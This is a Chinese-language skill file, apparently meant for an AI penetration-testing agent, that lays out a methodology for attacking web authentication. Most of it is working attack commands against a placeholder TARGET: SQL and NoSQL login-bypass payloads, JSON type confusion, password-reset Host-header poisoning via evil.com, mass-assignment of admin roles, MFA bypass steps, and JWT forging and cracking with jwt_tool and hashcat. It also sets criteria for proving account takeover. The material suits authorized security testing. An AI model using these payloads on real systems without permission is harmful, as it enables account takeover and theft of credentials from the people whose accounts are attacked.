---
name: web-auth-attack-deep
description: 判断登录、注册、找回密码、会话、MFA、JWT、OAuth 等认证环节是否存在绕过或接管风险时调用。含 9 类认证攻击的判定与利用阶梯，以及"证明接管"的严格标准。
---

# 认证与会话攻击深挖

**适用**：登录页、注册流程、找回密码、MFA 验证、会话管理、JWT/OAuth/SAML 认证。

**核心原则**：认证类漏洞的终点是**证明能接管他人账号**，不是"发现一个疑似绕过"。返回 200 不等于登录成功，要拿到只有该身份才有的数据。

---

## 一、认证攻击面清单（按优先级）

| # | 面 | 典型缺陷 |
|---|---|---|
| 1 | 登录接口 | SQLi、数组注入、类型混淆、默认口令 |
| 2 | 密码策略 | 无锁定 → 爆破；弱口令 |
| 3 | 找回密码 | token 可预测/不过期/可复用、Host 头投毒、响应泄露 |
| 4 | 注册 | 重复注册覆盖、邮箱验证绕过、批量赋值设 role |
| 5 | MFA | 响应篡改、验证码复用、无速率限制、备用码枚举、MFA 绑定绕过 |
| 6 | 会话 | 固定、退出不失效、Cookie 属性缺陷、JWT 缺陷 |
| 7 | JWT | alg:none、弱密钥、kid 注入、jku/x5u、算法混淆 |
| 8 | OAuth | redirect_uri 绕过、CSRF(state)、code 复用、scope 提权 |
| 9 | 认证逻辑 | 前后端不一致、多步流程跳步、token 与身份分离 |

---

## 二、登录绕过（第 1 类）

```bash
# 基线
curl -s -X POST http://TARGET/api/login -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"wrong"}' -w "\n%{http_code}\n"

# ① SQLi 绕过
-d '{"username":"admin'\'' --","password":"x"}'
-d '{"username":"admin'\'' OR '\''1'\''='\''1","password":"x"}'

# ② 数组注入（PHP 弱比较 / NoSQL）
-d 'username[]=admin&password[]=admin'
-d '{"username":{"$ne":null},"password":{"$ne":null}}'
-d '{"username":{"$gt":""},"password":{"$gt":""}}'

# ③ 类型混淆（JSON）
-d '{"username":"admin","password":true}'
-d '{"username":"admin","password":0}'
-d '{"username":"admin","password":{"$ne":1}}'

# ④ 参数污染 / 覆盖
-d 'username=attacker&username=admin&password=x'
-d '{"username":"attacker","username":"admin","password":"x"}'

# ⑤ 大小写 / 空白
-d '{"username":"ADMIN","password":"admin"}'
-d '{"username":"admin ","password":"admin"}'
-d '{"username":"admin\t","password":"admin"}'

# ⑥ 默认口令（少量试，别爆破）
admin/admin, admin/123456, admin/password, test/test, root/root
```

**判定**：返回 token / session / 跳转后台，**且**能用该 token 访问 `/api/me` 拿到管理员数据 → 确认。

---

## 三、找回密码（第 3 类，接管率最高）

```bash
# ① 响应差异泄露用户存在
curl -s -X POST http://TARGET/api/forgot -d '{"email":"exists@x.com"}'
curl -s -X POST http://TARGET/api/forgot -d '{"email":"nobody@x.com"}'
# 文案/状态码/响应长度不同 → 用户枚举

# ② token 可预测
# 连续请求两次，对比 token：是否自增、是否时间戳、是否 base64(用户id+时间)
for i in 1 2 3; do curl -s -X POST http://TARGET/api/forgot -d '{"email":"you@x.com"}' | grep -oE '[A-Za-z0-9_-]{16,}'; done

# ③ token 不过期 / 可复用
# 拿到 token 后先改一次密码，再用同一个 token 改第二次 → 仍成功 = 不过期

# ④ token 与用户解绑（改 token 里的用户标识）
# 若 token = base64(userId:hash)，改 userId 为受害者 id

# ⑤ Host 头投毒（重置链接用 Host 拼）
curl -s -X POST http://TARGET/api/forgot \
  -H "Host: evil.com" -d '{"email":"you@x.com"}'
# 若邮件里的链接变成 http://evil.com/reset?token=... → 可劫持

# ⑥ 验证码/邮箱验证绕过
# 提交空验证码、提交 code=000000、删除 code 参数、重复提交同一 code
```

**判定**：能用自己控制的 token / 链接重置**他人**密码，并能用新密码登录该账号 → 确认（critical）。

---

## 四、注册与批量赋值（第 4 类）

```bash
# ① 响应里带 role，注册时直接塞
curl -s -X POST http://TARGET/api/register -H "Content-Type: application/json" \
  -d '{"username":"new1","password":"P@ssw0rd123","email":"n@x.com","role":"admin","isAdmin":true,"is_active":true,"balance":99999}'
# 注册后立即 /api/me 看 role

# ② 重复注册覆盖（用已存在邮箱注册，看是否覆盖原账号密码）
curl -s -X POST http://TARGET/api/register -d '{"username":"victim","password":"newpass","email":"victim@x.com"}'
# 然后用 newpass 登录 victim → 覆盖成功 = 接管

# ③ 邮箱验证绕过
# 注册后不验证邮箱，直接访问需要已验证的接口/资源

# ④ 邀请/推荐流程
# 邀请链接的 inviter_id 可改 → 归属篡改
```

---

## 五、MFA 绕过（第 5 类）

```
① 响应篡改：提交任意 code，拦截响应把 {"verified":false} 改成 true
   （仅客户端校验时有效，需浏览器或代理验证）

② 直接跳步：MFA 验证页直接访问 /dashboard（不提交 code）

③ 验证码复用：同一 code 提交两次都成功

④ 无速率限制：6 位 code 可爆破（100 万次，需估算能否接受）

⑤ 备用码：/api/mfa/backup-codes 是否泄露、是否可枚举

⑥ 绑定绕过：新设备绑定流程是否跳过旧 MFA 验证

⑦ 空 code / null / 数组
   code=、code=null、code[]=000000

⑧ 换 MFA 类型：短信改邮箱，是否无需旧 2FA 验证
```

**判定**：绕过 MFA 后进入已登录状态且能访问需 MFA 保护的资源 → 确认。

---

## 六、会话（第 6 类）

```bash
# ① 会话固定：登录前后 session id 是否相同
curl -s -c /tmp/c1 http://TARGET/login -o /dev/null
SID1=$(grep -oE 'SESSIONID[[:space:]]+[^[:space:]]+' /tmp/c1 | awk '{print $2}')
curl -s -b /tmp/c1 -c /tmp/c1 -X POST http://TARGET/login -d 'user=a&pass=b' -o /dev/null
SID2=$(grep -oE 'SESSIONID[[:space:]]+[^[:space:]]+' /tmp/c1 | awk '{print $2}')
[ "$SID1" = "$SID2" ] && echo "会话固定风险：登录后未更换 SID"

# ② 退出不失效
TOKEN=$(登录拿到的 token)
curl -s -X POST http://TARGET/api/logout -H "Authorization: Bearer $TOKEN"
curl -s http://TARGET/api/me -H "Authorization: Bearer $TOKEN" -w "\n%{http_code}\n"
# 仍 200 → 退出不失效

# ③ Cookie 属性
curl -sI http://TARGET/login | grep -i 'set-cookie'
# 检查 HttpOnly / Secure / SameSite
```

---

## 七、JWT（第 7 类）

```bash
# 用 jwt_tool（已装）一次跑完常见攻击
jwt_tool <token> -M at          # 全部攻击模式
jwt_tool <token> -X a           # alg:none
jwt_tool <token> -X k           # kid 注入
jwt_tool <token> -C -d /opt/wordlists/passwords-100k.txt   # 弱密钥爆破

# 手动：解析
echo $TOKEN | cut -d. -f1 | base64 -d 2>/dev/null
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null

# 弱密钥 hashcat
echo "$TOKEN" > /tmp/jwt.txt
hashcat -m 16500 /tmp/jwt.txt /opt/wordlists/passwords-100k.txt
```

**判定**：伪造 token 后访问 `/api/me` 返回**目标身份的数据** → 确认。

---

## 八、OAuth / SAML（第 8 类）

```
OAuth：
① redirect_uri 绕过（用 web-redirect-cors-deep 的绕过阶梯）
② state 缺失/可预测 → CSRF 绑定攻击者账号
③ code 复用（同一 code 换两次 token）
④ scope 提权（请求 scope=admin）
⑤ 隐式流 token 泄露（fragment 被 JS 读取）

SAML：
① 签名剥离（删 Signature 节点）
② XSW（签名包装：把恶意断言包在被签名的断言里）
③ 注释截断、命名空间混淆
④ 证书混淆（用自己证书签名并塞进 KeyInfo）
```

---

## 九、证明"接管"的标准（关键）

```
必须同时满足：
1. 用绕过/伪造手段拿到了目标身份的有效凭证（token / session / 新密码）
2. 用该凭证调用 /api/me 或等价接口，返回【目标账号】的数据（不是自己的）
3. 目标账号的标识（id / email）与受害者一致

只是"登录返回 200 但 /api/me 还是我自己的身份" → 不算接管，记 inferred
```

---

## 十、取证与写回

```
vulnclass:
  auth-bypass  → 认证绕过
  ato          → 账号接管
  jwt          → JWT 伪造
  oauth        → OAuth 缺陷
  session      → 会话缺陷
  mfa-bypass   → MFA 绕过

severity:
  critical → 能接管任意账号（含管理员）/ 重置任意用户密码
  high     → 能绕过 MFA、能绕过登录但影响限于自身权限
  medium   → 会话固定、退出不失效、用户枚举
  low      → 仅信息泄露
```

**证据链（接管类必须三条）**：
```
traffic_refs = [
  {role:"baseline", note:"受害者身份的 /api/me 返回（证明目标账号存在及其数据）"},
  {role:"proof",    note:"绕过/伪造的登录请求 + 返回的 token"},
  {role:"verification", note:"用该 token 调 /api/me，返回受害者数据"}
]
```

排除时：
```
record_fact(
  summary="<登录接口> 未发现认证绕过",
  detail="试过 SQLi 绕过(3种闭合)、数组注入、JSON 类型混淆(true/0/$ne)、参数污染、大小写空白；均返回 401 或认证失败；JWT 试了 alg:none 与弱密钥爆破(top10万)，均被拒",
  confidence="inferred"
)
```

---

## 十一、完成定义

- [ ] 登录接口：6 类绕过都试过
- [ ] 找回密码：响应差异、token 可预测性、token 复用、Host 头投毒
- [ ] 注册：批量赋值 role 字段、重复注册覆盖
- [ ] MFA：跳步、复用、空值、数组
- [ ] 会话：登录前后 SID 对比、退出后 token 有效性
- [ ] JWT：jwt_tool 全部模式 + hashcat 弱密钥
- [ ] 若涉及 OAuth/SAML：redirect_uri 与签名绕过
- [ ] 确认接管 → finding 带 baseline+proof+verification 三条流量
- [ ] 排除 → fact 列明试过的每一类
